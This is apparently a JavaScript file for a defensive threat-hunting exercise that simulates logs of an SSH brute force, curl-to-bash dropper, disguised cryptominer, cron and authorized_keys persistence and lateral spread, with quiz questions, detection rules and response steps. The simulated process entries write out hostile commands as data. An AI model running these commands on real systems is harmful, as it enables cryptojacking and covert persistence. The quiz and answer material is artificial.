/*
 * Case: Hot Box — Lattice Lane Analytics
 * Linux cloud servers: SSH brute force → password login on a service account →
 * curl | bash → disguised cryptominer → cron + SSH key persistence → spread.
 *
 * Sources: ssh (sshd auth log), process (auditd exec), network, file
 */
(function (root) {
  'use strict';
  const HUNT = root.HUNT;
  const { rng, T, eventLog } = HUNT.util;

  const DATE = '2026-08-14';
  const ORG = 'Lattice Lane Analytics';

  function build() {
    const { rnd, pick, between } = rng(81426);
    const log = eventLog();
    const add = log.add;

    const BASTION = { host: 'bastion', ip: '10.0.0.5' };
    const WEB1 = { host: 'web-01', ip: '10.0.1.11' };
    const WEB2 = { host: 'web-02', ip: '10.0.1.12' };
    const API = { host: 'api-01', ip: '10.0.1.21' };
    const DB = { host: 'db-01', ip: '10.0.2.31' };
    const CI = '10.0.0.40';
    const APPS = [WEB1, WEB2, API];
    const ATK = '203.0.113.91';
    const DROP = '198.51.100.150';
    const POOL = { host: 'pool.xmr-relay.net', ip: '198.51.100.160', port: 3333 };
    const ENGINEERS = [['p.nakamura', '192.0.2.61'], ['a.okafor', '192.0.2.74'], ['j.lindqvist', '192.0.2.88'], ['m.reyes', '192.0.2.95']];
    const MINER = '/tmp/.X11-unix/.cache/kworkerd';

    const ssh = (sec, h, user, src_ip, method, result, reason) => add(sec, 'ssh', { host: h.host, user, src_ip, method, result, reason: reason || '-' });
    const proc = (sec, h, user, process, parent, cmd) => add(sec, 'process', { host: h.host, user, process, parent, cmd, pid: between(2000, 64000) });
    const net = (sec, h, dest_ip, dest_port, process, bytes_out, bytes_in) =>
      add(sec, 'network', { host: h.host, src_ip: h.ip, dest_ip, dest_port, proto: { 22: 'ssh', 80: 'http', 443: 'https', 5432: 'postgres' }[dest_port] || 'tcp', process, bytes_out, bytes_in });
    const file = (sec, h, user, process, action, path) => add(sec, 'file', { host: h.host, user, process, action, path, prev_path: '-' });

    // ================= background =================
    // CI deploys over SSH with a key, every 30 minutes
    for (let s = T(0, 12); s < T(9, 0); s += 1800 + between(-60, 60)) {
      APPS.forEach((h, i) => {
        ssh(s + i * 4, h, 'deploy', CI, 'publickey', 'success');
        proc(s + i * 4 + 2, h, 'deploy', 'bash', 'sshd', 'bash -c "cd /srv/app && git pull -q && systemctl --user restart app"');
        proc(s + i * 4 + 3, h, 'deploy', 'git', 'bash', 'git pull -q');
      });
    }
    // apps talk to the database, health checks, package mirrors
    for (let s = 20; s < T(9, 0); s += between(40, 110)) {
      const h = pick(APPS);
      net(s, h, DB.ip, 5432, h === API ? 'gunicorn' : 'node', between(800, 6000), between(2000, 90000));
    }
    APPS.concat([DB, BASTION]).forEach((h) => {
      for (let hr = 0; hr < 9; hr++) {
        proc(T(hr, 17) + between(0, 120), h, 'root', 'run-parts', 'cron', 'run-parts --report /etc/cron.hourly');
        if (rnd() < 0.4) net(T(hr, 18) + between(0, 120), h, '91.189.91.83', 80, 'apt', 900, between(20000, 400000));
      }
      proc(T(6, 25), h, 'root', 'logrotate', 'cron', '/usr/sbin/logrotate /etc/logrotate.conf');
    });

    // internet background noise: scanners poking the bastion (normal, all fail)
    [['192.0.2.211', 8], ['192.0.2.227', 5], ['192.0.2.239', 11]].forEach(([ip, n]) => {
      let s = between(T(0, 30), T(7, 30));
      for (let i = 0; i < n; i++) { ssh(s, BASTION, pick(['root', 'admin', 'ubuntu', 'oracle', 'test']), ip, 'password', 'failure', 'Invalid user or password'); s += between(2, 9); }
    });

    // engineers in the morning: laptop → bastion → servers, with keys
    ENGINEERS.forEach(([u, ip]) => {
      const s = between(T(7, 40), T(8, 40));
      ssh(s, BASTION, u, ip, 'publickey', 'success');
      const h = pick([WEB1, WEB2, API, DB]);
      ssh(s + 30, h, u, BASTION.ip, 'publickey', 'success');
      proc(s + 40, h, u, 'bash', 'sshd', '-bash');
      ['uptime', 'top -b -n 1 | head -20', 'journalctl -u app --since "1 hour ago"', 'df -h'].forEach((c, k) => proc(s + 60 + k * 25, h, u, c.split(' ')[0], 'bash', c));
    });
    // red herring: an engineer pipes an installer to bash on web-02 (legit, from a known vendor)
    proc(T(8, 21, 4), WEB2, 'p.nakamura', 'curl', 'bash', 'curl -sSL https://repo.datacollector.io/install.sh');
    proc(T(8, 21, 4), WEB2, 'p.nakamura', 'bash', 'bash', 'sudo bash');
    net(T(8, 21, 5), WEB2, '192.0.2.130', 443, 'curl', 1200, 48210);

    // ================= the intrusion =================
    // 1) brute force against api-01, which had port 22 open to the internet by mistake
    const users = ['root', 'admin', 'ubuntu', 'test', 'postgres', 'oracle', 'git', 'deploy', 'jenkins', 'user', 'ftp', 'support'];
    let s = T(2, 10, 3);
    for (let i = 0; i < 412; i++) {
      ssh(s, API, users[i % users.length], ATK, 'password', 'failure', 'Invalid user or password');
      s += between(1, 5);
    }
    ssh(T(2, 31, 44), API, 'deploy', ATK, 'password', 'success');

    // 2) look around
    const A = (sec, process, parent, cmd) => proc(sec, API, 'deploy', process, parent, cmd);
    A(T(2, 31, 50), 'bash', 'sshd', '-bash');
    A(T(2, 32, 2), 'uname', 'bash', 'uname -a');
    A(T(2, 32, 9), 'id', 'bash', 'id');
    A(T(2, 32, 20), 'grep', 'bash', 'grep -c processor /proc/cpuinfo');
    A(T(2, 32, 41), 'sudo', 'bash', 'sudo -l');
    A(T(2, 33, 5), 'cat', 'bash', 'cat /etc/passwd');
    A(T(2, 33, 30), 'ls', 'bash', 'ls -la /home/deploy/.ssh');

    // 3) curl | bash: kill rivals, drop the miner, persist
    const infect = (h, t0) => {
      const P = (dt, process, parent, cmd) => proc(t0 + dt, h, 'deploy', process, parent, cmd);
      P(0, 'curl', 'bash', `curl -s http://${DROP}/x.sh`);
      P(0, 'bash', 'bash', 'bash');
      net(t0 + 1, h, DROP, 80, 'curl', 310, 4210);
      P(3, 'pkill', 'bash', 'pkill -f xmrig');
      P(4, 'pkill', 'bash', 'pkill -f kdevtmpfsi');
      P(6, 'mkdir', 'bash', 'mkdir -p /tmp/.X11-unix/.cache');
      P(8, 'curl', 'bash', `curl -s -o ${MINER} http://${DROP}/k`);
      net(t0 + 9, h, DROP, 80, 'curl', 290, 2874112);
      file(t0 + 12, h, 'deploy', 'curl', 'create', MINER);
      P(13, 'chmod', 'bash', `chmod +x ${MINER}`);
      P(15, 'kworkerd', 'bash', `${MINER} -o ${POOL.host}:${POOL.port} -u 44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A -k --cpu-max-threads-hint=95 -B`);
      P(18, 'crontab', 'bash', `(crontab -l 2>/dev/null; echo "@reboot ${MINER} >/dev/null 2>&1") | crontab -`);
      file(t0 + 18, h, 'deploy', 'crontab', 'modify', '/var/spool/cron/crontabs/deploy');
      P(21, 'bash', 'bash', 'echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK9mQe2rx0b3Yh7VtSWq0l8nN4jZq6KkPp9cTgYv2xLd x@x" >> /home/deploy/.ssh/authorized_keys');
      file(t0 + 21, h, 'deploy', 'bash', 'modify', '/home/deploy/.ssh/authorized_keys');
      P(24, 'bash', 'bash', 'unset HISTFILE; history -c');
      for (let m = t0 + 20; m < T(9, 0); m += 60 + between(-4, 4)) net(m, h, POOL.ip, POOL.port, 'kworkerd', between(300, 700), between(200, 900));
    };
    infect(API, T(2, 35, 12));

    // 4) spread to web-01 with deploy's own key (the CI key is trusted everywhere)
    A(T(2, 47, 30), 'ssh', 'bash', 'ssh -o StrictHostKeyChecking=no deploy@web-01');
    net(T(2, 47, 31), API, WEB1.ip, 22, 'ssh', 4200, 3100);
    ssh(T(2, 47, 32), WEB1, 'deploy', API.ip, 'publickey', 'success');
    proc(T(2, 47, 35), WEB1, 'deploy', 'bash', 'sshd', '-bash');
    infect(WEB1, T(2, 48, 10));
    // tried the database too, but deploy's key isn't allowed there
    A(T(2, 52, 4), 'ssh', 'bash', 'ssh -o StrictHostKeyChecking=no deploy@db-01');
    ssh(T(2, 52, 5), DB, 'deploy', API.ip, 'publickey', 'failure', 'Permission denied (publickey)');

    return log.finish();
  }

  HUNT.registerCase({
    id: 'LLA-2026-0814',
    slug: 'hot-box',
    title: 'Hot Box',
    org: ORG,
    DATE,
    difficulty: 'Intermediate',
    est: '40–60 min',
    tagline: 'The cloud bill spiked overnight and two servers are pinned at 100% CPU. Find out who is mining crypto on your Linux boxes.',
    learn: [
      'Read Linux sshd logs',
      'Spot SSH brute force among normal internet noise',
      'Catch password logins on a key-only account',
      'Recognise curl | bash droppers',
      'Find miners hiding as kernel threads',
      'Hunt cron and authorized_keys persistence',
    ],
    sources: ['ssh', 'process', 'network', 'file'],
    briefing:
      'Friday, Aug 14, 8:50 AM. A billing alert fired overnight, and api-01 and web-01 have been at 100% CPU since around 3 AM. Nobody deployed anything new. ' +
      'You have SSH, process (auditd), network and file logs from the servers since midnight. Find out how they got in, what is running, and how it survives a reboot.',
    placeholder: 'source=ssh result=failure | stats count by src_ip, host   |   press / to focus',
    examples: [
      ['source=ssh | stats count by result, method', 'How do people normally log in here, with keys or passwords?'],
      ['source=ssh result=failure | stats count by src_ip, host | sort -count', 'Failed logins by source. Some internet noise is normal.'],
      ['source=process | rare process', 'Rare commands on a server are worth a look.'],
      ['source=network | stats count by dest_ip, dest_port | sort -count', 'Where are the servers connecting to?'],
    ],
    fields: {
      ssh: 'host, user, src_ip, method (publickey · password), result, reason',
      process: 'host, user, process, parent, cmd, pid',
      network: 'host, src_ip, dest_ip, dest_port, proto, process, bytes_out, bytes_in',
      file: 'host, user, process, action (create · modify), path',
    },
    build,
    QUESTIONS: [
      {
        id: 'q1', title: 'Knocking', norm: 'ip', hash: 'bb5fea4b',
        prompt: 'Several IPs tried to guess SSH passwords overnight. One of them hammered a server hundreds of times. Which IP?',
        hint: 'source=ssh result=failure | stats count by src_ip, host | sort -count . A handful of failures on the bastion is everyday internet noise.',
        mitre: 'T1110.001 · Brute Force: Password Guessing',
        explain: 'Over 400 guesses in about 20 minutes against api-01, which should never have had SSH open to the internet. The small scanners on the bastion were background noise.',
      },
      {
        id: 'q2', title: 'Wrong door', norm: 'user', hash: '69ba4273',
        prompt: 'The brute force eventually worked. Which account got in?',
        hint: 'Same IP, result=success. Then compare how that account normally logs in: source=ssh user=<it> | stats count by src_ip, method',
        mitre: 'T1078.003 · Valid Accounts: Local Accounts',
        explain: 'deploy normally logs in only from the CI runner with a key. Password login should have been disabled. A weak password on a service account was all it took.',
      },
      {
        id: 'q3', title: 'First foothold', norm: 'time', hash: '36ac5cf7',
        prompt: 'At what time did the attacker first log in successfully? (HH:MM)',
        hint: 'source=ssh src_ip=<attacker> result=success',
        mitre: 'T1078.003 · Valid Accounts: Local Accounts',
        explain: 'From here on, every command ran as deploy. The first ones (uname, id, counting CPU cores) are what miners check: how much computing power did I just get?',
      },
      {
        id: 'q4', title: 'In disguise', norm: 'proc', hash: '2ae36003',
        prompt: 'The miner was renamed to look like a Linux kernel thread. What name did it run under?',
        hint: 'Look at what ran from /tmp: source=process cmd="/tmp/*"',
        mitre: 'T1036.005 · Masquerading: Match Legitimate Name',
        explain: 'Real kernel threads (kworker) never run from /tmp, never take command-line arguments, and never connect to the internet. The -o pool:port argument gives it away as XMRig.',
      },
      {
        id: 'q5', title: 'Mining pool', norm: 'num', hash: 'ec669537',
        prompt: 'The miner connects to a mining pool all night. Which destination port does it use?',
        hint: 'source=network process=kworkerd | stats count by dest_ip, dest_port',
        mitre: 'T1496 · Resource Hijacking',
        explain: '3333 is a common Stratum (mining protocol) port. Servers that only serve web traffic have no reason to make long-lived outbound connections like this.',
      },
      {
        id: 'q6', title: 'Back after reboot', norm: 'word', hash: '5d316b1d',
        prompt: 'The attacker added a cron job so the miner restarts with the server. What cron schedule keyword did they use?',
        hint: 'source=process process=crontab and read the echo.',
        mitre: 'T1053.003 · Scheduled Task/Job: Cron',
        explain: '@reboot runs a job every time the machine starts. Killing the miner process alone would only work until the next restart.',
      },
      {
        id: 'q7', title: 'Spare key', norm: 'file', hash: 'a9ef1085',
        prompt: 'They also left themselves a way back in that no password reset would close. Which file did they append to?',
        hint: 'source=file action=modify',
        mitre: 'T1098.004 · Account Manipulation: SSH Authorized Keys',
        explain: 'Adding their own public key to authorized_keys means they can log in as deploy even after the password changes. Always check it after an SSH compromise.',
      },
      {
        id: 'q8', title: 'Spreading', norm: 'host', hash: '1d52aa00',
        prompt: 'The miner spread to a second server using credentials already on the first. Which server?',
        hint: 'Look for SSH logins that come from api-01\'s own address (10.0.1.21): source=ssh src_ip=10.0.1.21',
        mitre: 'T1021.004 · Remote Services: SSH',
        explain: 'The CI key in deploy\'s .ssh folder was trusted on every app server. The attempt on db-01 failed only because that key was never allowed there.',
      },
    ],
    DETECTIONS: [
      {
        id: 'd1', title: 'SSH brute force',
        prompt: 'Write a rule that flags SSH brute forcing without alerting on the everyday scanners that try a few passwords.',
        hint: 'Count failures per source and host, then pick a threshold well above the noise: | stats count by src_ip, host | search count>=50',
        truth: (e) => e.source === 'ssh' && e.src_ip === '203.0.113.91' && e.result === 'failure',
        iocs: ['203.0.113.91'],
        example: 'source=ssh result=failure | stats count by src_ip, host | search count>=50',
        explain: 'Volume thresholds separate real attempts from background scanning. Better still: no SSH open to the internet, and keys only.',
      },
      {
        id: 'd2', title: 'Password login that should never happen',
        prompt: 'Every legitimate login in this environment uses a key. Write a rule that catches a successful password login.',
        hint: 'Filter on the login method and result.',
        truth: (e) => e.source === 'ssh' && e.result === 'success' && e.method === 'password',
        iocs: ['203.0.113.91', 'deploy', 'api-01'],
        example: 'source=ssh result=success method=password',
        explain: 'When you know what normal looks like (keys only), the exception is the alert. This rule fires on day one of any password-based break-in.',
      },
      {
        id: 'd3', title: 'Program running from /tmp',
        prompt: 'Write a rule that catches programs executed out of /tmp, wherever they hide and whatever they are called.',
        hint: 'The cmd field starts with the program path. A wildcard only at the end anchors it to the start.',
        truth: (e) => e.source === 'process' && /^\/tmp\//.test(e.cmd || ''),
        iocs: ['kworkerd', '.x11-unix', '198.51.100.150', 'xmr-relay'],
        example: 'source=process cmd="/tmp/*"',
        explain: 'World-writable folders like /tmp, /dev/shm and /var/tmp are where droppers put payloads. Many teams mount them noexec to block this outright.',
      },
    ],
    REPORT_FACTS: [
      { label: 'Includes the attacker IP', any: ['203.0.113.91'] },
      { label: 'Names the compromised account', any: ['deploy'] },
      { label: 'Identifies the cryptominer', any: ['kworkerd', 'miner', 'mining', 'xmrig'] },
      { label: 'Covers persistence', any: ['cron', '@reboot', 'authorized_keys'] },
      { label: 'Says where it spread', any: ['web-01'] },
    ],
    CHAIN: [
      ['02:10', '412 SSH password guesses against api-01 from 203.0.113.91', 'q1'],
      ['02:31', 'Password login as deploy succeeds', 'q3'],
      ['02:32', 'Recon: uname, id, CPU count, sudo -l, /etc/passwd', null, 'T1082 · System Information Discovery'],
      ['02:35', 'curl | bash dropper kills rival miners and starts kworkerd from /tmp', 'q4'],
      ['02:35', 'Miner connects to a mining pool on port 3333', 'q5'],
      ['02:35', '@reboot cron job and an attacker SSH key added', 'q7'],
      ['02:47', 'Spreads to web-01 with the trusted CI key; db-01 refuses it', 'q8'],
    ],
    response: [
      'Kill kworkerd, remove /tmp/.X11-unix/.cache, the @reboot cron entry and the attacker key in authorized_keys on api-01 and web-01.',
      'Close SSH to the internet on api-01 (security group) and set PasswordAuthentication no everywhere.',
      'Rotate the deploy password and its CI key; restrict that key to the CI runner\'s IP with a from= option.',
      'Block 203.0.113.91, 198.51.100.150 and the mining pool; mount /tmp noexec on servers.',
      'Rebuilding both servers from a clean image is safer than cleaning them in place.',
    ],
  });
})(typeof window !== 'undefined' ? window : globalThis);
